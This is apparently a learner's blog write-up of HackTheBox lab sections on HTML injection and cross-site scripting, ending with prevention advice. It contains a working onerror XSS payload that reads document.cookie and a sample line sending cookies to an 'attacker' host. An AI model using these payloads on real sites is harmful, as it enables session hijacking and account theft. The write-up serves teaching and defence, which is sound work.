Part 4 of HTB **Introduction to Web Applications**, sections 8–9: **HTML injection** and **Cross-Site Scripting (XSS)**. This is where the front end stops being something I just read and becomes something I can **inject into**. Lab answers are hidden.

## 1. The root cause: unsanitised input

Web apps take input everywhere: names, comments, search boxes. That input should be **validated** (is it the expected type and format?) and **sanitised** (are dangerous characters neutralised?) before it's displayed.

The module makes an important point: some input **never reaches the back end**. It's processed and displayed entirely in the browser by JavaScript. So input has to be handled safely on **both** sides: on the front end for input that stays there, and on the back end because front-end checks can always be bypassed (Part 2).

## 2. HTML injection

**HTML injection** happens when user input is put into the page **as HTML** instead of as plain text. The browser can't tell the developer's HTML from mine, so it renders both.

### The vulnerable page

The module's example is a page that asks for your name and displays it:

```javascript
function inputFunction() {
    var input = prompt("Please enter your name", "");
    if (input != null) {
        document.getElementById("output").innerHTML = "Your name is " + input;
    }
}
```

The bug is **`innerHTML`**. Whatever I type is inserted into the DOM **as HTML**, with no filtering at all.

### Testing it

Enter a small piece of HTML instead of a name. If it's **rendered** rather than printed as text, the page is vulnerable:

```html
<style> body { background-image: url('https://academy.hackthebox.com/images/logo.svg'); } </style>
```

If the background changes, the page treated my input as code. A safe test is a harmless tag like `<b>test</b>`: if "test" shows up **bold**, it's injectable.

### What an attacker does with it

- **Fake login forms:** inject a convincing login box that sends credentials to the attacker's server
- **Defacement:** change the page's look, insert ads, or replace it entirely, which badly hurts the company's reputation
- **Malicious links**, and as the next section shows, **XSS**

### The lab question (no answer)

The question asks what's displayed if your "name" is an HTML **link** tag. Think about what the browser does with an `<a>` tag: it doesn't show the tag itself, only the **link text** between the opening and closing tags, as a clickable link. Then add the page's own prefix in front of it.

## 3. Cross-Site Scripting (XSS)

If a page lets me inject HTML, it may also let me inject **JavaScript**. That's **XSS**. HTML injection changes what the page *looks like*. XSS changes what the page *does*, running my code in the victim's browser **as if it came from the website**.

### The three types

| Type | Where the payload lives | Example |
|---|---|---|
| **Reflected XSS** | In the request, and the server immediately reflects it back | A search page that shows "No results for *[your input]*" |
| **Stored XSS** | Saved in the **database**, then served to **every** visitor | A comment or forum post with a script in it |
| **DOM XSS** | Never touches the server: client-side JS writes input straight into the DOM | The name page above (`innerHTML`) |

**Stored is the most dangerous**, because one injection hits everyone who views the page, including admins.

### The module's payload, explained

```html
#"><img src=/ onerror=alert(document.cookie)>
```

Piece by piece:

1. **`#">`**: closes off whatever attribute or tag the input lands in, so the rest is treated as new HTML. It's not strictly needed on this page, but it's a common habit for breaking out of attributes.
2. **`<img src=/`**: creates an image pointing to `/`, which isn't a real image, so it **fails to load**.
3. **`onerror=`**: an event handler that runs JavaScript when the image fails, which it always will.
4. **`alert(document.cookie)`**: shows the page's **cookies** in a popup.

Why not just use `<script>alert(1)</script>`? Because **scripts inserted through `innerHTML` don't run**. Browsers block that on purpose. Event handlers like `onerror` and `onload` *do* run, which is why `<img onerror>` is the classic DOM XSS payload. **This is the most useful detail in the section.**

### Why cookies matter

Cookies often hold the **session ID**, the value that keeps you logged in. If an attacker steals it, they can **become you without knowing your password**.

The `alert()` only proves it works. A real attacker would send the cookie to their own server, e.g. `new Image().src='https://attacker/?c='+document.cookie`. Two common defences:

- **`HttpOnly` cookies** can't be read by JavaScript at all, which kills this specific theft.
- **Content Security Policy (CSP)** restricts which scripts are allowed to run.

### The lab (no answer)

Same name page, same idea. Use the module's payload, or your own version of it, as your "name", and the cookie value appears in the popup. Submit only the value after `cookie=`.

## 4. Prevention

- **Treat input as text, not code.** Use `textContent` instead of `innerHTML` when displaying user input.
- **Encode output:** turn `<` into `&lt;` and `>` into `&gt;` before showing it, so the browser displays the characters instead of running them.
- **Sanitise HTML** when you really must allow some, with a library like **DOMPurify** (which this blog uses to render posts safely).
- **Validate on the back end**, and mark session cookies **HttpOnly**. Add a **CSP** as a second layer.

## Cheat sheet

```text
HTML injection = input rendered as HTML (fake forms, defacement)
XSS = input rendered as JavaScript, running as the website in the victim's browser
Reflected (in the request) · Stored (in the DB, hits everyone) · DOM (client-side only)
Test: <b>test</b> renders bold → injectable
<script> via innerHTML won't run → use <img src=/ onerror=...>
document.cookie → session theft (blocked by HttpOnly)
Fix: textContent not innerHTML · encode output · DOMPurify · CSP · back-end validation
```

*Introduction to Web Applications: about 53% done. Next: CSRF, then the back end (servers, databases, APIs).*

— Tides
